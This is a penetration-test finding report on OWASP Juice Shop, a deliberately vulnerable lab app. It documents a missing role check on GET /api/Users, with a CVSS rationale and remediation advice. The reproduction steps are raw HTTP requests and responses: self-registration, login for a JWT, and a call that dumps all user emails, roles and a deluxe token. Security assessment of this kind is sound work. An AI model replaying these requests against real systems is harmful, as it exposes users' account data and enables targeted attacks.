# Broken Function-Level Access Control on `GET /api/Users` (Low-Privilege Customer Token)

## Summary
Any authenticated, low-privilege `customer`-role account — obtainable via self-service registration, no verification required — can call `GET /api/Users` and receive the full user table: all 25 accounts in this instance, including 6 `admin`-role accounts, their emails, roles, and `deluxeToken` values. There is no server-side role check gating this endpoint beyond "is the requester authenticated at all." (Note: a prior test in this engagement confirmed the fully anonymous, unauthenticated request to this same endpoint correctly returns `401 Unauthorized` — the access-control gap is specifically the missing *role* check once any valid token is presented, not a missing auth check entirely.)

## Severity

**CVSS 3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
**Base Score:** 6.5 (Medium)

**Metric rationale** — based strictly on the request/response pair captured and reproduced below:
- **Attack Vector (AV): Network** — plain HTTP request to the app's listening port.
- **Attack Complexity (AC): Low** — a single unmodified `GET` with a valid bearer token; no special conditions.
- **Privileges Required (PR): Low** — a valid session is required (confirmed: the identical anonymous request returns `401`), but that session requires only the lowest privilege tier (`customer`), which is self-service and required no email verification or approval in this test — registration to exploitable token took two requests. I scored `Low` rather than `None` because CVSS's definition of `Low` is exactly "basic capabilities... typically affecting only settings and files owned by the user" — but I'm flagging in prose that the *practical* barrier this represents is minimal, since CVSS Base has no slot for "how easy the privilege is to obtain."
- **User Interaction (UI): None** — the attacker issues the request directly.
- **Scope (S): Unchanged** — the disclosure happens within the same security authority (the Juice Shop API); no evidence of an escape into a different component was tested or observed.
- **Confidentiality (C): High** — the response is not a partial or single-record leak; it is the complete contents of the `Users` table (all 25 records that existed at test time), including every admin account's email address and role. CVSS's `High` confidentiality is defined as "all resources within the impacted component" being divulged — that's what was captured. (The `password` field is absent from this specific response — Sequelize appears to scope it out of this route by default — so this does **not** include password hashes; I'm not claiming that.)
- **Integrity (I): None** — only `GET` was tested; no write capability was demonstrated.
- **Availability (A): None** — no availability impact was tested or observed.

## Affected Endpoint(s)
- `GET /api/Users` — authenticated as any `customer`-role user.

Target: OWASP Juice Shop, Docker container `juice-shop` on kali (`192.168.100.11:3000`). All requests issued from Burp Suite through the SSH tunnel workaround (`ssh -N -L 13000:localhost:3000 kali`, Burp → `http://127.0.0.1:13000`) documented in `methodology/environment-notes.md`.

## Reproduction Steps

**1. Register a throwaway low-privilege account**
```
POST /api/Users HTTP/1.1
Host: 127.0.0.1:13000
Content-Type: application/json
Accept: application/json
Connection: close
Content-Length: 93

{"email":"tester-a1b2@example.com","password":"TestPass123!","passwordRepeat":"TestPass123!"}
```
```
HTTP/1.1 201 Created
Location: /api/Users/25
Content-Type: application/json; charset=utf-8
Content-Length: 314

{"status":"success","data":{"username":"","role":"customer","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/default.svg","isActive":true,"id":25,"email":"tester-a1b2@example.com","updatedAt":"2026-09-20T18:32:48.411Z","createdAt":"2026-09-20T18:32:48.411Z","deletedAt":null}}
```

**2. Log in as that account to obtain a JWT**
```
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:13000
Content-Type: application/json
Accept: application/json
Connection: close
Content-Length: 61

{"email":"tester-a1b2@example.com","password":"TestPass123!"}
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 808

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6InRlc3Rlci1hMWIyQGV4YW1wbGUuY29tIiwicGFzc3dvcmQiOiI0ODAzNDFhMGFhMjVhMGQ1Njk3YTYwNmQ0OTUxN2RmZCIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIwLjAuMC4wIiwicHJvZmlsZUltYWdlIjoiL2Fzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdC5zdmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMDktMjAgMTg6MzI6NDguNDExICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMDktMjAgMTg6MzI6NDguNDExICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6NiwiaWF0IjoxNzg5OTI5MTc1fQ.muLQiHnmHT5pQFiLcsOQvdsiDm-3YhqqDJpdiBsCfMWO5KhoEKgAmg9CUSpSKmuHAJOZniup5W4ArzQllSppXxuktxHceRBdrY9WMdRPyOAvQChO7urmztRvKvN8jekv-Qx2_awO31fxZGe8snlMaWNpwqZU9P6k2Rk9DCOy50Y","bid":6,"umail":"tester-a1b2@example.com"}}
```

**3. Request the full user table with that low-privilege token**
```
GET /api/Users HTTP/1.1
Host: 127.0.0.1:13000
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6InRlc3Rlci1hMWIyQGV4YW1wbGUuY29tIiwicGFzc3dvcmQiOiI0ODAzNDFhMGFhMjVhMGQ1Njk3YTYwNmQ0OTUxN2RmZCIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIwLjAuMC4wIiwicHJvZmlsZUltYWdlIjoiL2Fzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdC5zdmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjYtMDktMjAgMTg6MzI6NDguNDExICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjYtMDktMjAgMTg6MzI6NDguNDExICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImJpZCI6NiwiaWF0IjoxNzg5OTI5MTc1fQ.muLQiHnmHT5pQFiLcsOQvdsiDm-3YhqqDJpdiBsCfMWO5KhoEKgAmg9CUSpSKmuHAJOZniup5W4ArzQllSppXxuktxHceRBdrY9WMdRPyOAvQChO7urmztRvKvN8jekv-Qx2_awO31fxZGe8snlMaWNpwqZU9P6k2Rk9DCOy50Y
Accept: application/json
Connection: close

```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 6906
ETag: W/"1afa-BqdW9J8QG1OuCSelybtEaF+h6dw"

{"status":"success","data":[
  {"id":1,"email":"admin@juice-sh.op","role":"admin", ...},
  {"id":4,"username":"bkimminich","email":"bjoern.kimminich@gmail.com","role":"admin", ...},
  {"id":5,"email":"ciso@juice-sh.op","role":"deluxe","deluxeToken":"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d", ...},
  {"id":6,"email":"support@juice-sh.op","role":"admin", ...},
  ... 25 records total ...
]}
```
*(full 6,906-byte body captured; excerpted above to the records that best demonstrate impact — all 25 records were present, spanning `admin`, `customer`, `deluxe`, and `accounting` roles.)*

**4. Reproduced** — the identical request was sent a second time immediately after; the response was byte-for-byte identical (same `ETag: W/"1afa-BqdW9J8QG1OuCSelybtEaF+h6dw"`, same `Content-Length: 6906`, same 25 records).

## Impact
Based strictly on the evidence above: any user who can self-register a `customer` account (no email verification, no approval gate observed) can enumerate the entire user base of the application — every registered email address, every account's role (including which accounts are `admin`), and the `deluxeToken` value for `deluxe`-tier accounts. This is a direct roadmap for targeted follow-up attacks (credential stuffing against named admin emails, social engineering, or targeting the `deluxeToken`s specifically). This write-up does not claim password hashes were disclosed — they were not present in this response.

## Remediation
- Add a role check to the `GET /api/Users` route (and any other `/api/*` collection route exposing account data) requiring `role === 'admin'`, rejecting non-admin authenticated requests with `403`.
- Audit all other `/api/*` Sequelize auto-CRUD resources for the same missing-role-check pattern — this endpoint's behavior suggests the app may rely on authentication alone as a proxy for authorization across this resource family.

## References
- CWE-862: Missing Authorization
- CWE-285: Improper Authorization
- OWASP API Security Top 10: API5:2023 Broken Function Level Authorization
- `methodology/juice-shop-hypotheses.md` — hypothesis #1
